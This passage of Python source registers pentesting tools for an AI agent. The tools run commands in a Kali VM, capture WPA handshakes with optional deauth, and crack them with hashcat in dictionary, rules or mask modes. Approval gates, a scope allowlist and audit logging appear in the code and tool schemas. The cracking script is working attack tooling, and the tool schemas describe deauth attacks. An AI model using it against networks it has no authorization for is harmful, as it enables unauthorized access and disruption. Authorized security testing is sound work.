                  "ts": time.time(), "raw_tail": sout.strip()[-400:]}
        _save_artifact(ctx, session_id, record)
        _audit(ctx, {k: record[k] for k in ("ts", "run_id", "session_id", "event", "bssid", "approval",
                                            "handshake_captured", "hash22000_ready")})
        if parsed.get("MON") == "NONE":
            record["error"] = "monitor mode could not be enabled (adapter passed through to the VM? driver loaded?)"
        elif seen == "no":
            # The BSSID never appeared in the probe scan: don't blame "no client" or escalate to
            # deauth — the address itself is unproven. Resolve the real BSSID from the router prefix:
            # the given WiFi address and the live BSSID of the same router share their first 5 octets
            # (the 2.4/5 GHz, guest-SSID, mesh case), so a full scan finds the address that is on air.
            aps, _tail = _scan_aps(ctx, iface)
            siblings = _same_router_aps(aps, bssid)
            record["related_bssids"] = siblings
            if siblings:
                shown = ", ".join(f"{a['bssid']} (essid='{a['essid'] or '?'}' ch {a['channel'] or '?'})"
                                  for a in siblings)
                record["error"] = (f"BSSID {bssid} is not on air, but the same router is broadcasting: {shown}. "
                                   "Capture the one you want by its real BSSID (add it to wifi-scope first), or "
                                   f"call wifi_capture(essid=...) to let the tool resolve it. Do NOT deauth {bssid}.")
            else:
                record["error"] = (f"BSSID {bssid} was not seen on air, and no AP sharing its router prefix "
                                   f"({_router_prefix(bssid)}:xx) is in range either. Check the address, the "
                                   "adapter's band (2.4 vs 5 GHz), range, or whether the AP is powered on.")
        elif observed_essid and essid and observed_essid.lower() != essid.lower():
            record["warning"] = (f"BSSID {bssid} is on air but broadcasts ESSID '{observed_essid}', not the "
                                 f"'{essid}' you named — confirm this is the intended network before cracking.")
        return json.dumps(record, ensure_ascii=False)
    except subprocess.TimeoutExpired:
        return json.dumps({"error": "capture timed out at the transport layer; check wifi_capture artifacts/VM.",
                           "run_id": run_id})
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


# ---- wifi: offline crack (no radio) --------------------------------------------------------

def _crack_script(cap, wordlist, max_runtime, attack, rule, mask):
    """hashcat -m 22000 with three attack modes:
      wordlist  -a 0 <wordlist>                     (dictionary)
      rules     -a 0 -r <rule> <wordlist>           (dictionary + mutation rules)
      mask      -a 3 <mask>                          (brute-force a character pattern)
    All bounded by --runtime. Cracking needs no root, so no sudo here."""
    tpl = r'''
set +e
CAP=@CAP@; WL=@WL@; MAX=@MAX@; ATTACK=@ATTACK@; RULE=@RULE@; MASK=@MASK@
case "$CAP" in
  *.22000) H="$CAP" ;;
  *) H="${CAP%.*}.22000"; hcxpcapngtool -o "$H" "$CAP" >/dev/null 2>&1 ;;
esac
if [ ! -s "$H" ]; then echo "NOHASH"; exit 0; fi
case "$ATTACK" in
  mask)
    if [ -z "$MASK" ]; then echo "NOMASK"; exit 0; fi
    hashcat -m 22000 -a 3 --runtime "$MAX" "$H" "$MASK" >/dev/null 2>&1 ;;
  rules)
    if [ ! -s "$WL" ]; then echo "NOWORDLIST=$WL"; exit 0; fi
    if [ ! -s "$RULE" ]; then echo "NORULE=$RULE"; exit 0; fi
    hashcat -m 22000 -a 0 -r "$RULE" --runtime "$MAX" "$H" "$WL" >/dev/null 2>&1 ;;
  *)
    if [ ! -s "$WL" ]; then echo "NOWORDLIST=$WL"; exit 0; fi
    hashcat -m 22000 -a 0 --runtime "$MAX" "$H" "$WL" >/dev/null 2>&1 ;;
esac
echo "SHOW:"
hashcat -m 22000 "$H" --show 2>/dev/null | head -10
echo "ENDSHOW"
'''
    repl = {"@CAP@": shlex.quote(cap), "@WL@": shlex.quote(wordlist), "@MAX@": shlex.quote(str(max_runtime)),
            "@ATTACK@": shlex.quote(attack), "@RULE@": shlex.quote(rule), "@MASK@": shlex.quote(mask or "")}
    for k, v in repl.items():
        tpl = tpl.replace(k, v)
    return tpl


def wifi_crack(ctx, args, session_id="", **kwargs):
    """Offline crack a captured handshake/PMKID (.cap or .22000 in the VM) with hashcat -m 22000
    against a wordlist (default ~/wordlists/rockyou.txt). No radio; runs in the VM over SSH."""
    run_id = uuid.uuid4().hex[:12]
    try:
        cap = (args.get("capture") or "").strip()
        wordlist = (args.get("wordlist") or "~/wordlists/rockyou.txt").strip()
        max_runtime = max(30, min(int(args.get("max_runtime", 10800)), 10800))  # default/ceiling 180 min
        attack = (args.get("attack") or "wordlist").strip().lower()
        if attack not in ("wordlist", "rules", "mask"):
            attack = "wordlist"
        rule = (args.get("rule") or "/usr/share/hashcat/rules/best64.rule").strip()
        mask = (args.get("mask") or "").strip()
        if not cap:
            return json.dumps({"error": "capture (path to a .cap or .22000 in the VM) is required", "run_id": run_id})
        if attack == "mask" and not mask:
            return json.dumps({"error": "attack='mask' needs a `mask`, e.g. '?d?d?d?d?d?d?d?d' (8 digits) or "
                               "'?u?l?l?l?l?l?d?d'. Note: WPA2 brute-force is only feasible for short/patterned keys.",
                               "run_id": run_id})
        ok_vm, detail = _vm_reachable(ctx)
        if not ok_vm:
            return json.dumps({"error": f"Kali VM unreachable — not run. {detail}", "run_id": run_id})

        proc = _ssh_exec(ctx, _crack_script(cap, wordlist, max_runtime, attack, rule, mask), max_runtime + 60)
        sout = proc.stdout or ""
        if "NOHASH" in sout:
            return json.dumps({"error": f"No crackable hash from {cap} (no handshake/PMKID captured?).", "run_id": run_id})
        if "NOWORDLIST" in sout:
            return json.dumps({"error": f"Wordlist not found in the VM: {wordlist}", "run_id": run_id})
        if "NORULE" in sout:
            return json.dumps({"error": f"Rule file not found in the VM: {rule}", "run_id": run_id})
        if "NOMASK" in sout:
            return json.dumps({"error": "mask attack needs a valid mask", "run_id": run_id})
        cracked = []
        grab = False
        for line in sout.splitlines():
            if line.strip() == "SHOW:":
                grab = True
                continue
            if line.strip() == "ENDSHOW":
                break
            if grab and ":" in line:
                cracked.append(line.strip())
        # 22000 --show format: HASH*...:ap_mac:sta_mac:ESSID:PASSWORD
        keys = []
        for c in cracked:
            parts = c.split(":")
            if len(parts) >= 2:
                keys.append({"essid": parts[-2], "password": parts[-1]})
        record = {"run_id": run_id, "session_id": session_id, "event": "wifi_crack", "capture": cap,
                  "attack": attack, "wordlist": wordlist if attack != "mask" else None,
                  "rule": rule if attack == "rules" else None, "mask": mask if attack == "mask" else None,
                  "max_runtime": max_runtime, "backend": "parallels",
                  "cracked": bool(keys), "keys": keys, "ts": time.time(), "raw_tail": sout.strip()[-400:]}
        _save_artifact(ctx, session_id, record)
        _audit(ctx, {"ts": record["ts"], "run_id": run_id, "session_id": session_id, "event": "wifi_crack",
                     "capture": cap, "cracked": bool(keys)})
        return json.dumps(record, ensure_ascii=False)
    except subprocess.TimeoutExpired:
        return json.dumps({"error": "crack timed out at the transport layer; it may still be running in the VM.",
                           "run_id": run_id})
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


# ---- registration --------------------------------------------------------------------------

def register(ctx):
    ctx.register_tool(
        name="aunda_vm_run", toolset="aunda",
        schema={"name": "aunda_vm_run",
                "description": "Run ANY command in the Parallels Kali VM (full Kali CLI toolset) over SSH — the VM-only backend that replaces docker exec. Enforces the in-scope host allowlist (out-of-scope is blocked), logs every attempt to the audit trail, and gates every command with human approval on the Mac. By default the first command unlocks auto-approve once via Hermes' sudo-password prompt (type the Mac password in Hermes), then later commands run without re-prompting for a time window; declining falls back to per-command approval. Auto-approve skips only the prompt — scope + audit always apply. Fails closed with a clear message if the VM is unreachable (SSH not enabled). No automatic retry after denial or a transport failure.",
                "parameters": {"type": "object", "properties": {
                    "command": {"type": "string"},
                    "target": {"type": "string"},
                    "explanation": {"type": "string"},
                    "timeout": {"type": "integer", "minimum": 1, "maximum": 3600, "default": 300}},
                    "required": ["command", "target", "explanation"],
                    "additionalProperties": False}},
        handler=lambda args, **kw: run_command(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_up", toolset="aunda",
        schema={"name": "aunda_vm_up",
                "description": "Start the Parallels Kali VM (prlctl start) so pentest commands can run, and report whether SSH into it works. Safe to call when it is already running. No approval prompt.",
                "parameters": {"type": "object", "properties": {}, "additionalProperties": False}},
        handler=lambda args, **kw: up(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_down", toolset="aunda",
        schema={"name": "aunda_vm_down",
                "description": "Stop the Parallels Kali VM (prlctl stop) when the engagement is done. Safe to call when it is already stopped. No approval prompt.",
                "parameters": {"type": "object", "properties": {}, "additionalProperties": False}},
        handler=lambda args, **kw: down(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_status", toolset="aunda",
        schema={"name": "aunda_vm_status",
                "description": "Report the Parallels Kali VM state (prlctl status), whether SSH is reachable, auto-approve time left, and the latest 20 command records for this session.",
                "parameters": {"type": "object", "properties": {}, "additionalProperties": False}},
        handler=lambda args, **kw: status(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_scope", toolset="aunda",
        schema={"name": "wifi_scope",
                "description": "Manage the AUTHORIZED wireless-target allowlist (~/.aunda/wifi-scope): 'status' lists it, 'add'/'remove' a target (an ESSID or a BSSID AA:BB:CC:DD:EE:FF), 'clear' empties it. wifi_capture refuses any AP that is not in this list, and an EMPTY list authorizes nothing (fail-closed). 'add' GRANTS authorization and so needs fresh human approval every time — the model cannot self-authorize a target; if the human declines, it is not added. Put only networks you own or have written authorization to test.",
                "parameters": {"type": "object", "properties": {
                    "action": {"type": "string", "enum": ["status", "add", "remove", "clear"], "default": "status"},
                    "target": {"type": "string", "description": "ESSID or BSSID (required for add/remove)"}},
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_scope(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_capture", toolset="aunda",
        schema={"name": "wifi_capture",
                "description": "Capture a WPA/WPA2 handshake or PMKID from an AUTHORIZED access point, in the Parallels Kali VM over the passed-through USB adapter. The target BSSID (or ESSID) MUST be in wifi-scope or it is refused; every run needs human approval on the Mac and is audited. Enables monitor mode, auto-detects the channel if omitted, captures for `duration` seconds (bounded, self-terminating), then restores the adapter. `deauth` (default false) sends a few deauth frames to speed the handshake and ALWAYS requires fresh approval — use only against an AP you are authorized to disrupt. Returns whether a handshake/PMKID was captured and the VM-side file paths for wifi_crack. It first probes to confirm the BSSID is actually on air: if the address is not seen it returns an error with `bssid_seen_on_air=false` (verify the SSID→BSSID mapping with a scan — do NOT retry with deauth), and it reports the `observed_essid` the BSSID really broadcasts so you can tell a name from an address. If you pass `essid` and no valid `bssid`, it SCANS and resolves the ESSID to its real BSSID + channel itself (the right way — never hand-type a MAC); if the ESSID maps to several BSSIDs (e.g. 2.4/5 GHz radios) it returns them under `resolved` and you pick one.",
                "parameters": {"type": "object", "properties": {
                    "bssid": {"type": "string", "description": "target AP MAC AA:BB:CC:DD:EE:FF (must be in wifi-scope). Optional IF you pass `essid` — then the tool resolves the BSSID by scanning. A user-typed 'Name:MAC' is not proof of the real BSSID"},
                    "essid": {"type": "string", "description": "target network name; must be in wifi-scope. If given without a valid bssid, the tool scans and resolves it to the real BSSID + channel"},
                    "channel": {"type": "integer", "description": "AP channel; omit to auto-detect"},
                    "duration": {"type": "integer", "minimum": 15, "maximum": 600, "default": 90, "description": "capture seconds"},
                    "deauth": {"type": "boolean", "default": False, "description": "send deauth frames to speed handshake (disruptive; needs fresh approval)"},
                    "client": {"type": "string", "description": "optional specific client MAC to deauth (default: broadcast)"}},
                    "required": ["bssid"],
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_capture(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_crack", toolset="aunda",
        schema={"name": "wifi_crack",
                "description": "Offline-crack a captured WPA handshake/PMKID (a .cap or .22000 file in the VM, from wifi_capture) with hashcat -m 22000. No radio needed; runs in the VM over SSH, bounded by max_runtime. Three attack modes: 'wordlist' (dictionary, default, uses ~/wordlists/rockyou.txt), 'rules' (dictionary + mutation rules, default best64.rule — catches common variations), 'mask' (brute-force a character pattern via `mask`, e.g. '?d?d?d?d?d?d?d?d' for 8 digits or a known ISP default pattern). Note: full WPA2 brute-force of a strong random key is NOT feasible on CPU; masks only help for short/patterned keys. Returns the recovered ESSID/password if found. Only run on captures from networks you are authorized to test.",
                "parameters": {"type": "object", "properties": {
                    "capture": {"type": "string", "description": "VM path to the .cap or .22000 (from wifi_capture's capture_cap/capture_22000)"},
                    "attack": {"type": "string", "enum": ["wordlist", "rules", "mask"], "default": "wordlist", "description": "dictionary | dictionary+rules | mask/brute-force"},
                    "wordlist": {"type": "string", "description": "VM path to the wordlist (default ~/wordlists/rockyou.txt); for wordlist/rules"},
                    "rule": {"type": "string", "description": "VM path to a hashcat rule file (default /usr/share/hashcat/rules/best64.rule); for attack='rules'"},
                    "mask": {"type": "string", "description": "hashcat mask for attack='mask', e.g. '?d?d?d?d?d?d?d?d' or '?u?l?l?l?l?d?d?d'"},
                    "max_runtime": {"type": "integer", "minimum": 30, "maximum": 10800, "default": 10800, "description": "max seconds hashcat runs (default 10800 = 180 min)"}},
                    "required": ["capture"],
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_crack(ctx, args, **kw))
